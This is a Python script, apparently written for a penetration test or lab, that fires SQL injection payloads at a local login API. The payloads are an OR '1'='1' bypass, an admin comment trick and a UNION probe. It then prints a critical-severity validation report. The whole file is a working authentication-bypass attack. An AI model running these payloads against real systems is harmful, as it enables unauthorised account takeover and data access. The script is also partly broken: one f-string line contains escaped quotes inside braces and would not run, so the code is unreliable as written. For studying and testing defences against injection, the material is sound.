#!/usr/bin/env python3
import requests
import json

# Target endpoint
LOGIN_URL = "http://127.0.0.1:4000/api/login"

def test_sqli_payload(username, password="x"):
    """Test SQL injection payload on login endpoint"""
    payload = {
        "username": username,
        "password": password
    }
    
    try:
        response = requests.post(
            LOGIN_URL,
            json=payload,
            headers={"Content-Type": "application/json"},
            timeout=5
        )
        return response.status_code, response.json()
    except Exception as e:
        return None, str(e)

print("="*70)
print("SQL INJECTION - FINAL VALIDATION REPORT")
print("="*70)
print(f"Target: {LOGIN_URL}")
print(f"Vulnerability Type: SQL Injection - Authentication Bypass")
print("="*70)

# Test 1: Universal OR injection (bypass auth)
print("\n[TEST 1] Authentication Bypass - OR '1'='1'")
status, resp = test_sqli_payload("' OR '1'='1'--", "x")
print(f"  Payload: username='{\' OR \'1\'=\'1\'}--', password=x")
print(f"  Status: {status}")
if status == 200:
    print(f"  Response: {resp}")
    print("  ✓ CONFIRMED - Authentication bypass successful")
else:
    print(f"  ✗ Failed or different behavior")

# Test 2: Comment-based bypass with admin username
print("\n[TEST 2] Target Admin Account - 'admin'--")
status, resp = test_sqli_payload("'admin'--", "x")
print(f"  Payload: username='\'admin\'--', password=x")
print(f"  Status: {status}")
if status == 200:
    print(f"  Response: {resp}")
    print("  ✓ CONFIRMED - Logged in as admin")
elif status == 500:
    print(f"  Response: {resp}")
    print("  ⚠️ SQL error (expected with wrong syntax)")

# Test 3: Error-based injection evidence
print("\n[TEST 3] Error-Based Evidence")
status, resp = test_sqli_payload("' UNION SELECT", "x")
print(f"  Payload: username='\' UNION SELECT', password=x")
print(f"  Status: {status}")
if status == 500 and 'error' in str(resp).lower():
    print(f"  Response: {resp}")
    print("  ✓ SQL error exposed - confirms backend uses SQL")

print("\n" + "="*70)
print("VULNERABILITY SUMMARY")
print("="*70)
print("[!] Vulnerability: SQL Injection on Authentication Endpoint")
print("[!] Severity: CRITICAL")
print("[!] Impact: Full authentication bypass, potential data access")
print("[!] CWE: CWE-89 (SQL Injection)")
print("="*70)
